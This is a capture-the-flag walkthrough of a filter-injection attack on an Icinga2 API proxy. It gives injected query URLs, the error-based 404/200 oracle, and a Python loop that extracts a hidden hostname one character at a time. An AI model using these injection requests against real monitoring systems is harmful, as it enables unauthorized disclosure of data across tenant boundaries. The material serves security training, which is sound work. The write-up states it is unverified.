# Web Medium Challenge - Icinga2 Filter Injection

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CD3D5BF3C866A126`
> Repository: WuerthPhoenix/wpctf2025
> Original path: challenges/web/medium/monitoring-dashboard/walkthrough.md
> Source: https://github.com/WuerthPhoenix/wpctf2025/blob/8dfbc16c6dcc43976fcd225208d5e466def5781a/challenges/web/medium/monitoring-dashboard/walkthrough.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Wpctf 2025
**Difficulty:** 

## Description

This challenge involves exploiting an Icinga2 API proxy that filters hosts based on user hostgroups. The goal is to extract a flag that exists as a hostname in the Icinga2 system through filter injection and error-based information disclosure.

## Concept

This challenge involves exploiting an Icinga2 API proxy that filters hosts based on user hostgroups. The goal is to extract a flag that exists as a hostname in the Icinga2 system through filter injection and error-based information disclosure.

## Objective

Reproduce the documented solution for Web Medium Challenge - Icinga2 Filter Injection and recover the flag.

## Prerequisites

- The application consists of: A Rust-based proxy server that authenticates users and filters Icinga2 API responses An Icinga2 monitoring system with hosts containing the flag A web interface for querying host information

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 2. API Endpoint Discovery
- 4. Filter Injection Vulnerability
- Step 2: Confirm Error-Based Behavior
- Step 2: Confirm Error-Based Behavior (command 2)

## Tools

python

## Phases

### recon: 2. API Endpoint Discovery

The UI uses the following request to get filtered host lists:

Documented artifact:
http://{host}:{port}/icinga2/v1/objects/hosts?host=

### exploitation: 4. Filter Injection Vulnerability

The proxy passes query parameters directly to Icinga2 without proper validation, allowing filter injection: However, this returns {"results":[]} because the proxy filters out hosts that don't belong to the user's tenant/hostgroup.

Documented artifact:
http://{host}:{port}/icinga2/v1/objects/hosts?filter=match("<REDACTED_FLAG>",host.name)

**Expected:** returns {"results":[]} because the proxy filters out hosts that don't belong to the user's tenant/hostgroup.

### analysis: Step 2: Confirm Error-Based Behavior

Test the error condition with known flag prefix: Test with non-matching prefix:

Documented artifact:
GET /icinga2/v1/objects/hosts?filter=match("<REDACTED_FLAG>",host.name)&&INVALID_FILTER
Response: 404 (confirms flag exists with this prefix)

### analysis: Step 2: Confirm Error-Based Behavior (command 2)

Test the error condition with known flag prefix: Test with non-matching prefix:

Documented artifact:
GET /icinga2/v1/objects/hosts?filter=match("XXX{*",host.name)&&INVALID_FILTER
Response: 200 (confirms no match)

### exfiltration: Step 3: Character-by-Character Extraction

Use the error condition to brute force each character:

```python
charset = string.ascii_lowercase + string.ascii_uppercase + string.digits + "!@#$%^&()_+-=[]{}|;':\",./<>?`~"
flag = "<REDACTED_FLAG>"

for char in charset:
    test_string = flag + char
    filter_query = f'match("{test_string}*",host.name)&&INVALID_FILTER'
    url = f"http://{host}:{port}/icinga2/v1/objects/hosts?filter={filter_query}"
    
    response = session.get(url)
    if response.status_code == 404:
        flag += char
        break
```

### exploitation: Solution

The complete exploit script automates this process: The script will output the flag character by character:

```bash
python3 exploit.py
```

**Expected:** [+] Found character: 'r' - Current flag: <REDACTED_FLAG>
[+] Found character: 'e' - Current flag: <REDACTED_FLAG>
[+] Found character: 'd' - Current flag: <REDACTED_FLAG>
...
[+] Final flag: <REDACTED_FLAG>

## Source

- Repository: `WuerthPhoenix/wpctf2025`
- Path: `challenges/web/medium/monitoring-dashboard/walkthrough.md`
- Commit: `8dfbc16c6dcc43976fcd225208d5e466def5781a`
- URL: https://github.com/WuerthPhoenix/wpctf2025/blob/8dfbc16c6dcc43976fcd225208d5e466def5781a/challenges/web/medium/monitoring-dashboard/walkthrough.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
